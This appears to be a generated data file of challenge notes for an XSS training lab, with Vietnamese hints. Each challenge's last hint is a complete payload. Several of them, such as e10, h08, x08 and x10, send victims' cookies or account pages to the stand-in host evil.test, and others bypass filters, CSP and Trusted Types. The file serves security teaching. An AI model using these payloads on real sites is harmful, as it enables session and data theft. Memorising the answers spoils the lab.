// AUTO-GENERATED từ tools/lab-data.mjs. CHỈ import ở server (trợ lý AI). Không chứa flag.
import "server-only";

export interface ChallengeNote {
  title: string;
  level: string;
  goal: string;
  start: string;
  desc: string;
  hints: string[];
}

export const NOTES: Record<string, ChallengeNote> = {
  "e01": {
    "title": "Reflected, no filter",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Ô tìm kiếm in thẳng tham số q vào HTML, không escape gì.",
    "hints": [
      "Mở tab Source và tìm từ khoá của bạn. Nó nằm giữa thẻ <p>, tức là trình duyệt sẽ đọc nó như HTML.",
      "Nếu q chứa một thẻ thì trình duyệt tạo thẻ đó thật. Thẻ nào chạy được JavaScript?",
      "Payload: ?q=<script>alert(1)</script>"
    ]
  },
  "e02": {
    "title": "Scripts that stay silent",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?name=Linh",
    "desc": "JavaScript trong trang đọc tham số name rồi gán vào innerHTML (DOM XSS). Thẻ <script> chèn qua innerHTML không chạy.",
    "hints": [
      "Xem Source: server không in name ra, chính JavaScript của trang làm việc đó bằng innerHTML.",
      "Theo chuẩn HTML, <script> chèn qua innerHTML không được thực thi. Hãy dùng một thẻ có event handler tự kích hoạt.",
      "Payload: ?name=<img src=x onerror=alert(1)>"
    ]
  },
  "e03": {
    "title": "Inside an attribute",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "q nằm trong value=\"...\" của thẻ input. Dấu < và > bị escape nhưng dấu nháy kép thì không.",
    "hints": [
      "Không mở được thẻ mới vì < > bị escape. Nhưng bạn đang đứng trong một thẻ rồi.",
      "Đóng thuộc tính value bằng dấu \" rồi thêm thuộc tính của riêng bạn. Event nào chạy mà không cần ai bấm? Gợi ý: autofocus.",
      "Payload: ?q=\" autofocus onfocus=alert(1) x=\"   (Trong khung xem thử Chrome có thể chặn autofocus, mở New tab hoặc gửi thẳng cho nạn nhân.)"
    ]
  },
  "e04": {
    "title": "Inside a JavaScript string",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?city=Hanoi",
    "desc": "city được nối thẳng vào một chuỗi JavaScript: var city = '...'.",
    "hints": [
      "Xem Source: input nằm trong thẻ <script>, giữa hai dấu nháy đơn. Bạn không cần thẻ HTML nào.",
      "Giống SQL injection: đóng chuỗi, viết lệnh của bạn, rồi comment phần đuôi bằng //.",
      "Payload: ?city=';alert(1)//"
    ]
  },
  "e05": {
    "title": "A link you control",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser. The victim clicks the button.",
    "start": "/?site=https://example.com",
    "desc": "site được escape đầy đủ rồi đặt vào href. Nạn nhân sẽ bấm vào link.",
    "hints": [
      "Mọi dấu nháy và < > đều bị escape nên không thoát ra được. Nhưng bạn quyết định toàn bộ giá trị href.",
      "href không chỉ nhận http và https. Có một scheme chạy code khi bấm vào.",
      "Payload: ?site=javascript:alert(1)"
    ]
  },
  "e06": {
    "title": "Stored in the guestbook",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/",
    "desc": "Sổ lưu bút lưu lời nhắn rồi in ra không escape. Ai mở trang cũng dính, kể cả nạn nhân (stored XSS).",
    "hints": [
      "Lần này payload không nằm trên URL. Trang giữ lại thứ bạn viết và đưa cho người mở sau.",
      "Viết một lời nhắn có chứa thẻ, rồi gửi nạn nhân tới chính trang này.",
      "Đăng lời nhắn <script>alert(1)</script>, rồi bấm Send to victim với URL http://e06.xss.test/"
    ]
  },
  "e07": {
    "title": "Everything after the hash",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/#overview",
    "desc": "Trang đọc location.hash rồi đưa vào innerHTML. Phần sau dấu # không bao giờ được gửi lên server.",
    "hints": [
      "Đổi chữ sau dấu # và xem trang thay đổi. Trong Source không thấy chữ đó: vì sao?",
      "location.hash đi qua decodeURIComponent rồi vào innerHTML, giống bài e02.",
      "Payload: #<img src=x onerror=alert(1)>"
    ]
  },
  "e08": {
    "title": "Stuck in a textarea",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?draft=Dear team",
    "desc": "draft nằm trong <textarea>. Mọi thẻ bên trong textarea chỉ là chữ, cho tới khi textarea đóng lại.",
    "hints": [
      "Thử <b>x</b>: nó hiện nguyên chữ. Textarea không đọc thẻ con.",
      "Chỉ có đúng một thẻ mà textarea hiểu: thẻ đóng của chính nó.",
      "Payload: ?draft=</textarea><script>alert(1)</script>"
    ]
  },
  "e09": {
    "title": "Hidden in a comment",
    "level": "easy",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?ref=newsletter",
    "desc": "Tham số ref không hiện trên trang vì dev in nó vào một HTML comment để debug.",
    "hints": [
      "Trên trang không thấy gì. Mở tab Source, tìm giá trị được tô màu.",
      "Input của bạn nằm trong <!-- ... -->. Comment kết thúc ở đâu?",
      "Payload: ?ref=--><script>alert(1)</script>"
    ]
  },
  "e10": {
    "title": "Your first stolen cookie",
    "level": "easy",
    "goal": "Send the victim's cookie to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "Giống e01 nhưng alert không đủ. Flag nằm trong cookie của nạn nhân, phải gửi nó về http://evil.test.",
    "hints": [
      "Trong JavaScript, cookie của trang nằm ở document.cookie. Khung xem thử của bạn không có cookie này, chỉ nạn nhân có.",
      "Bắt trình duyệt nạn nhân gửi một request tới http://evil.test/ có kèm cookie trên URL, ví dụ bằng fetch.",
      "Payload: ?q=<script>fetch('http://evil.test/?c='%2Bdocument.cookie)</script>   (dấu + trên URL là khoảng trắng nên phải viết %2B)"
    ]
  },
  "m01": {
    "title": "Removed only once",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Bộ lọc xoá <script>, on...= và javascript: nhưng chỉ chạy đúng một lượt.",
    "hints": [
      "Gửi <script>alert(1)</script> rồi xem Source: bộ lọc xoá thẻ chứ không chặn request.",
      "Sau khi xoá, phần còn lại được ghép lại. Nếu bạn nhét một thẻ vào giữa một thẻ khác thì sao?",
      "Payload: ?q=<scr<script>ipt>alert(1)</scr</script>ipt>"
    ]
  },
  "m02": {
    "title": "Lowercase only",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Danh sách chặn có script, on...= và javascript: nhưng so khớp phân biệt hoa thường.",
    "hints": [
      "Thử vài từ khoá xem từ nào bị chặn. Rồi thử viết chúng khác đi một chút.",
      "HTML không phân biệt hoa thường ở tên thẻ và tên thuộc tính. Bộ lọc thì có.",
      "Payload: ?q=<ScRiPt>alert(1)</sCrIpT>"
    ]
  },
  "m03": {
    "title": "No parentheses",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Request có dấu ( hoặc ) bị từ chối. Cần gọi hàm mà không dùng ngoặc tròn.",
    "hints": [
      "Thẻ vẫn chèn được, chỉ thiếu cách gọi hàm.",
      "JavaScript có tagged template: một hàm đứng ngay trước chuỗi backtick sẽ được gọi.",
      "Payload: ?q=<script>alert`1`</script>"
    ]
  },
  "m04": {
    "title": "No spaces, no script",
    "level": "medium",
    "goal": "Send the victim's cookie to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "Mọi khoảng trắng và thẻ <script> bị chặn. Phải lấy cookie của nạn nhân.",
    "hints": [
      "Cần một thẻ có event handler, nhưng giữa tên thẻ và thuộc tính phải có gì đó ngăn cách.",
      "Trình đọc HTML coi dấu / giữa tên thẻ và thuộc tính như khoảng trắng. Nhớ là dấu + trên URL cũng thành khoảng trắng, nên viết %2B.",
      "Payload: ?q=<svg/onload=fetch('http://evil.test/?'%2Bdocument.cookie)>"
    ]
  },
  "m05": {
    "title": "Blind: staff read the logs",
    "level": "medium",
    "goal": "Send the victim's cookie to http://evil.test.",
    "start": "/",
    "desc": "Trang ghi lại User-Agent của từng lượt xem. Nhân viên đọc chúng ở /logs, nơi bạn không vào được, và User-Agent được in ra không escape (blind XSS).",
    "hints": [
      "Trang có nhắc tới /logs. Bạn bị 403 nhưng nạn nhân thì không. Trong log có thứ gì do bạn gửi lên?",
      "User-Agent do trình duyệt gửi, nhưng curl -A cho bạn đặt giá trị tuỳ ý. Lệnh curl mẫu nằm ở mục Use curl.",
      "curl -A \"<script>fetch('http://evil.test/?'+document.cookie)</script>\" \"$LAB/\" rồi gửi nạn nhân tới http://m05.xss.test/logs"
    ]
  },
  "m06": {
    "title": "JSON inside a script tag",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?name=Linh",
    "desc": "name đi qua JSON.stringify rồi in vào thẻ <script>. Dấu nháy được escape đúng, nhưng HTML parser đọc trước JavaScript.",
    "hints": [
      "Dấu \" và \\ đều được escape đúng, không thoát chuỗi JavaScript được.",
      "Trình duyệt tìm điểm kết thúc của thẻ script trước khi JavaScript được đọc, kể cả khi nó nằm trong một chuỗi.",
      "Payload: ?name=</script><script>alert(1)</script>"
    ]
  },
  "m07": {
    "title": "The forgotten backslash",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Input trong chuỗi JavaScript: ' thành \\', < > & \" bị escape, nhưng bản thân dấu \\ thì không.",
    "hints": [
      "Gửi một dấu ' và xem Source: nó thành \\'. Còn dấu \\ thì sao?",
      "Nếu bạn tự đặt một dấu \\ ngay trước dấu ', dấu \\ mà bộ lọc thêm vào sẽ bị chính nó vô hiệu.",
      "Payload: ?q=\\';alert(1)//"
    ]
  },
  "m08": {
    "title": "An image that is a document",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/",
    "desc": "Trang nhận avatar dạng SVG và phục vụ nguyên văn ở /avatar.svg. SVG mở trực tiếp là một tài liệu chạy được script.",
    "hints": [
      "Trong thẻ <img>, SVG không chạy script. Nhưng file đó còn có địa chỉ riêng.",
      "Mở thẳng /avatar.svg thì trình duyệt coi nó là tài liệu. SVG có thẻ <script> của riêng nó.",
      "Lưu <svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg> rồi gửi nạn nhân tới http://m08.xss.test/avatar.svg"
    ]
  },
  "m09": {
    "title": "Decoded before it runs",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser. The victim clicks the button.",
    "start": "/?name=Linh",
    "desc": "name được HTML-escape đầy đủ rồi đặt trong onclick=\"greet('...')\". HTML parser giải mã entity trước khi JavaScript chạy.",
    "hints": [
      "Dấu ' thành &#39; trông rất an toàn. Nhưng ai đọc &#39; trước: HTML hay JavaScript?",
      "Giá trị thuộc tính được giải mã entity rồi mới đưa cho JavaScript. Coi như bạn đang ở trong chuỗi '...' bình thường.",
      "Payload: ?name=');alert(1)//"
    ]
  },
  "m10": {
    "title": "Scheme on the blocklist",
    "level": "medium",
    "goal": "Make alert() run in the victim's browser. The victim clicks the button.",
    "start": "/?site=https://example.com",
    "desc": "Giống e05 nhưng giá trị chứa javascript: (không phân biệt hoa thường) bị từ chối.",
    "hints": [
      "Bộ lọc tìm đúng chuỗi javascript: liền nhau. Trình duyệt có đọc URL y hệt như vậy không?",
      "Khi đọc URL, trình duyệt bỏ mọi ký tự tab và xuống dòng nằm bên trong.",
      "Payload: ?site=java%09script:alert(1)"
    ]
  },
  "h01": {
    "title": "Every known tag is blocked",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "WAF chặn mọi thẻ HTML chuẩn, cả svg và math. Thẻ tự đặt tên thì không có trong danh sách.",
    "hints": [
      "WAF có một danh sách tên thẻ. Nếu tên không nằm trong đó thì sao?",
      "Trình duyệt chấp nhận thẻ lạ như <xss> và vẫn gắn event handler. Cần thêm gì để nó nhận focus?",
      "Payload: ?q=<xss autofocus tabindex=1 onfocus=alert(1)>"
    ]
  },
  "h02": {
    "title": "Curly braces",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?name=Linh",
    "desc": "Server escape đúng, nhưng trang dùng template engine phía client tính mọi thứ trong {{ }}. Scope là một Proxy nên không thấy biến toàn cục (client-side template injection).",
    "hints": [
      "Không chèn được thẻ nào. Thử ?name={{7*7}} xem.",
      "{{alert(1)}} không chạy vì trong scope không có alert. Nhưng mọi giá trị trong JavaScript đều có constructor, và constructor của một hàm là Function.",
      "Payload: ?name={{name.constructor.constructor('alert(1)')()}}"
    ]
  },
  "h03": {
    "title": "Messages from strangers",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/",
    "desc": "Trang nghe sự kiện message rồi gán event.data vào innerHTML, không kiểm tra origin. Phải viết một trang exploit ở evil.test.",
    "hints": [
      "Xem Source: trang nhận dữ liệu từ đâu? Có kiểm tra ai gửi không?",
      "Trang nào cũng có thể nhúng trang này vào iframe rồi gọi postMessage tới nó. Trang exploit của bạn chính là trang đó.",
      "Exploit page: <iframe src=\"http://h03.xss.test/\" onload=\"this.contentWindow.postMessage('<img src=x onerror=alert(1)>','*')\"></iframe>"
    ]
  },
  "h04": {
    "title": "Nonce, but whose base?",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "CSP chỉ cho script có nonce. Trang nạp js/app.js bằng đường dẫn tương đối, đứng sau chỗ bạn chèn, và CSP thiếu base-uri.",
    "hints": [
      "Script của bạn không có nonce nên không chạy. Nhưng trong trang có sẵn một script có nonce.",
      "Script đó dùng đường dẫn tương đối. Thẻ nào đổi được gốc của mọi đường dẫn tương đối phía sau nó?",
      "URL: ?q=<base href=http://evil.test/>  và Exploit page: alert(1)   (evil.test trả nội dung đó cho mọi đường dẫn, đuôi .js thì là JavaScript)"
    ]
  },
  "h05": {
    "title": "Self is not safe",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "CSP script-src 'self'. Cùng origin có một API JSONP phản chiếu tham số callback thành JavaScript.",
    "hints": [
      "Inline script bị chặn, chỉ file cùng origin được chạy. Trong Source, trang đang nạp những script nào?",
      "api/greet trả về JavaScript mà bạn điều khiển được phần đầu.",
      "Payload: ?q=<script src=\"api/greet?callback=alert(1)//\"></script>"
    ]
  },
  "h06": {
    "title": "Clobbered",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?bio=<b>Hi</b>, I am Linh",
    "desc": "Bộ lọc chỉ cho vài thẻ vô hại với id, name, href, class. Script của trang đọc window.config.src để nạp badge (DOM clobbering).",
    "hints": [
      "Không có thẻ hay event nào chạy được code. Xem script của trang lấy window.config từ đâu.",
      "Phần tử có id sẽ trở thành biến toàn cục cùng tên. Hai phần tử cùng id tạo thành một tập hợp, truy cập con được qua name.",
      "Payload: ?bio=<a id=\"config\"></a><a id=\"config\" name=\"src\" href=\"data:text/javascript,alert(1)\"></a>"
    ]
  },
  "h07": {
    "title": "Polluted prototype",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?user[name]=Linh",
    "desc": "Bộ đọc query string dựng object lồng nhau và không chặn __proto__. Có một gadget: opts.banner mặc định không tồn tại, nếu có thì vào innerHTML.",
    "hints": [
      "Xem Source: user[name]=Linh trở thành object lồng nhau. Và opts.banner chưa từng được gán, vậy khi nào điều kiện đó đúng?",
      "Mọi object rỗng đều thừa kế từ Object.prototype. Đi tới đó bằng khoá __proto__.",
      "Payload: ?__proto__[banner]=<img src=x onerror=alert(1)>"
    ]
  },
  "h08": {
    "title": "The cookie is HttpOnly",
    "level": "hard",
    "goal": "Send the recovery code from the victim's /account page to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "Cookie không đọc được bằng JavaScript. Nhưng script của bạn chạy cùng origin nên đọc được trang /account của nạn nhân.",
    "hints": [
      "document.cookie rỗng. Thứ bạn cần nằm trên trang /account, mà trang đó hiện khác nhau với từng người.",
      "Script cùng origin gọi fetch được /account với tư cách nạn nhân. Đọc nội dung trả về rồi gửi đi.",
      "Payload: ?q=<script>fetch('account').then(r=>r.text()).then(t=>fetch('http://evil.test/?'%2BencodeURIComponent(t)))</script>"
    ]
  },
  "h09": {
    "title": "Decoded twice",
    "level": "hard",
    "goal": "Send the victim's cookie to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "Server lọc < > \" ' rồi mới URL-decode thêm một lần nữa trước khi in ra.",
    "hints": [
      "Gửi %3Cb%3E bị chặn. Gửi %253Cb%253E thì sao? Xem Source.",
      "Bộ lọc nhìn thấy %3C, còn trang in ra <. Mã hoá hai lần mọi ký tự bị cấm. Dấu + cũng cần: %252B.",
      "Payload: ?q=%253Cscript%253Efetch(%2527http://evil.test/%253F%2527%252Bdocument.cookie)%253C/script%253E"
    ]
  },
  "h10": {
    "title": "Markdown to markup",
    "level": "hard",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?md=**Hello** [docs](https://example.com)",
    "desc": "Trình dựng Markdown escape < > & trước, nhưng không escape dấu nháy kép khi ghép vào src=\"...\" của ảnh.",
    "hints": [
      "Thẻ HTML bị escape. Nhưng Markdown tự tạo thẻ cho bạn: thử một ảnh ![a](x) rồi xem Source.",
      "Địa chỉ ảnh rơi vào src=\"...\". Có ký tự nào thoát được khỏi đó mà không bị escape? Địa chỉ không được chứa khoảng trắng hay dấu ngoặc đóng.",
      "Payload: ?md=![a](x\"onerror=\"alert`1`)"
    ]
  },
  "x01": {
    "title": "Clean once, parsed twice",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?html=<b>Hello</b>",
    "desc": "Bộ sanitize dùng DOMParser, xoá thẻ và handler nguy hiểm, rồi lấy innerHTML gán vào trang (mutation XSS). DOMParser đọc HTML với scripting tắt, trang thật thì scripting bật.",
    "hints": [
      "Bộ lọc đọc HTML một lần, trang đọc lại kết quả lần nữa. Tìm một thẻ mà hai lần đọc hiểu khác nhau.",
      "noscript: khi scripting tắt, nội dung là HTML bình thường. Khi scripting bật, nội dung là chữ thô cho tới </noscript>. Thử giấu thẻ đóng trong một thứ mà bộ lọc bỏ qua, ví dụ comment.",
      "Payload: ?html=x<noscript><!--</noscript><img src=x onerror=alert(1)>--></noscript>"
    ]
  },
  "x02": {
    "title": "Strictly dynamic",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "CSP nonce + strict-dynamic, có đủ base-uri và object-src. Script tin cậy của trang nạp widget theo thuộc tính data-widget, và strict-dynamic truyền sự tin cậy cho script nó tạo ra (script gadget).",
    "hints": [
      "Mọi thẻ script bạn chèn đều bị chặn. Vậy phải nhờ một script đã được tin cậy.",
      "Script của trang tìm phần tử có data-widget rồi tạo script từ giá trị đó. Bạn chèn được HTML mà.",
      "Payload: ?q=<div data-widget=\"data:text/javascript,alert(1)\"></div>"
    ]
  },
  "x03": {
    "title": "No JavaScript at all",
    "level": "expert",
    "goal": "Send the recovery code from the victim's search page to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "CSP cấm mọi script, chỉ cho ảnh từ bất kỳ đâu. Mã khôi phục của nạn nhân nằm trong một input ẩn, đứng sau chỗ bạn chèn (dangling markup).",
    "hints": [
      "Không script nào chạy được. Nhưng ảnh thì nạp từ đâu cũng được, và URL của ảnh có thể mang theo dữ liệu.",
      "Mở một thuộc tính src bằng dấu ' mà không đóng lại. Trình duyệt sẽ nuốt mọi thứ phía sau cho tới dấu ' tiếp theo trong trang.",
      "Payload: ?q=<img src='http://evil.test/?"
    ]
  },
  "x04": {
    "title": "Six characters",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?expr=[]",
    "desc": "expr được đặt vào giữa thẻ script nhưng chỉ cho phép sáu ký tự [ ] ( ) ! +.",
    "hints": [
      "Chỉ có [ ] ( ) ! +. Trong JavaScript, ![] là false, và ![]+[] là chuỗi \"false\". Bạn vừa có được vài chữ cái.",
      "Lấy từng chữ cái từ các chuỗi như vậy, ghép thành tên thuộc tính, đi tới Function. Kỹ thuật này có tên và có sẵn công cụ: JSFuck.",
      "Dùng một bộ mã hoá JSFuck cho alert(1), rồi dán kết quả vào ?expr=. Ở bài này dấu + trên URL được giữ nguyên."
    ]
  },
  "x05": {
    "title": "Twelve characters at a time",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/",
    "desc": "Mỗi lời nhắn tối đa 12 ký tự, in ra không escape, tin mới nhất đứng đầu. Phải ghép payload từ nhiều tin.",
    "hints": [
      "Mười hai ký tự không đủ cho một payload, nhưng bạn đăng được nhiều tin trên cùng một trang.",
      "HTML nằm giữa hai tin sẽ làm hỏng JavaScript. Biến nó thành comment bằng /* và */. Nhớ là tin mới nhất đứng đầu.",
      "Đăng lần lượt: */</script>  rồi  */alert(1)/*  rồi  <script>/*"
    ]
  },
  "x06": {
    "title": "Trusted Types, untrusted policy",
    "level": "expert",
    "goal": "Send the victim's cookie to http://evil.test.",
    "start": "/?name=Linh",
    "desc": "Trusted Types bật, mọi innerHTML đi qua policy mặc định. Policy xoá <script, on...= và javascript: lặp tới khi sạch, nhưng regex on\\w+= không cho phép khoảng trắng trước dấu =.",
    "hints": [
      "Trusted Types chỉ bảo đảm chuỗi đi qua policy. Policy có tốt không là chuyện khác: đọc regex của nó.",
      "Regex cần dấu = đứng liền sau tên event. HTML có đòi hỏi như vậy không?",
      "Payload: ?name=<img src=x onerror =fetch('http://evil.test/?'%2Bdocument.cookie)>"
    ]
  },
  "x07": {
    "title": "Almost the right origin",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/",
    "desc": "Trang có kiểm tra event.origin nhưng bằng startsWith('http://x07.xss.test'). Mọi tên miền con của evil.test đều thuộc về người chơi.",
    "hints": [
      "Đọc kỹ phép so sánh origin. Nó hỏi origin bắt đầu bằng gì, không hỏi kết thúc ở đâu.",
      "Bạn sở hữu mọi tên miền con của evil.test. Tên nào bắt đầu bằng chuỗi được chấp nhận? Mọi địa chỉ đó đều trả về cùng một trang exploit.",
      "Exploit page: <script>if(location.host=='evil.test')location='http://x07.xss.test.evil.test/';else document.write('<iframe src=\"http://x07.xss.test/\" onload=\"this.contentWindow.postMessage(\\'<img src=x onerror=alert(1)>\\',\\'*\\')\"></iframe>')</script>"
    ]
  },
  "x08": {
    "title": "Short, with nowhere to send it",
    "level": "expert",
    "goal": "Send the recovery code from the victim's /account page to http://evil.test.",
    "start": "/?q=shoes",
    "desc": "q tối đa 64 ký tự và CSP default-src 'self' chặn mọi request ra ngoài. Flag ở /account của nạn nhân. Trang có sẵn mục ghi chú (POST notes) dùng chung.",
    "hints": [
      "Hai vấn đề tách biệt: payload phải ngắn, và fetch tới evil.test bị CSP chặn. Giải từng cái.",
      "Phần sau dấu # không bị tính độ dài: cho đoạn ngắn eval phần đó. Còn đường ra: CSP không chặn điều hướng trang, hoặc nhờ chính mục ghi chú của trang giữ hộ.",
      "Payload: ?q=<script>eval(unescape(location.hash.slice(1)))</script>#fetch('account').then(r=>r.text()).then(t=>location='http://evil.test/?'+encodeURIComponent(t))"
    ]
  },
  "x09": {
    "title": "Wide bytes eat backslashes",
    "level": "expert",
    "goal": "Make alert() run in the victim's browser.",
    "start": "/?q=shoes",
    "desc": "Input trong chuỗi JavaScript, addslashes đầy đủ cả \\, < > bị escape. Nhưng trang phục vụ với charset GBK: byte 0x81 ghép với 0x5c thành một ký tự.",
    "hints": [
      "Mọi dấu nháy và backslash đều được escape đúng theo từng byte. Xem header Content-Type: trình duyệt có đọc từng byte một không?",
      "Trong GBK, một byte từ 0x81 trở lên ghép với byte đứng sau thành một ký tự, kể cả khi byte sau là dấu \\ (0x5c) do bộ lọc thêm vào.",
      "Payload: ?q=%81%27;alert(1)//"
    ]
  },
  "x10": {
    "title": "BOSS: strangers, prototypes and a strict policy",
    "level": "expert",
    "goal": "Send the recovery code from the victim's /account page to http://evil.test.",
    "start": "/",
    "desc": "Chuỗi: origin check sai (regex không neo cuối), merge JSON không chặn __proto__, gadget opts.cdn nạp script dưới CSP nonce + strict-dynamic, rồi đọc /account và đưa ra ngoài khi connect-src chỉ cho 'self'.",
    "hints": [
      "Đọc script của trang theo thứ tự: ai được gửi message, dữ liệu được merge vào đâu, và script nào được nạp sau đó. Bạn đã gặp từng mảnh ở x07, h07 và x02.",
      "Gửi JSON có __proto__ chứa cdn để điều khiển địa chỉ script được nạp. CSP chặn fetch ra evil.test, nhưng không chặn việc điều hướng khung.",
      "Từ http://x10.xss.test.evil.test/, nhúng http://x10.xss.test/ rồi postMessage: {\"__proto__\":{\"cdn\":\"data:text/javascript,fetch('account').then(r=>r.text()).then(t=>location='http://evil.test/?'+encodeURIComponent(t))\"}}"
    ]
  }
};
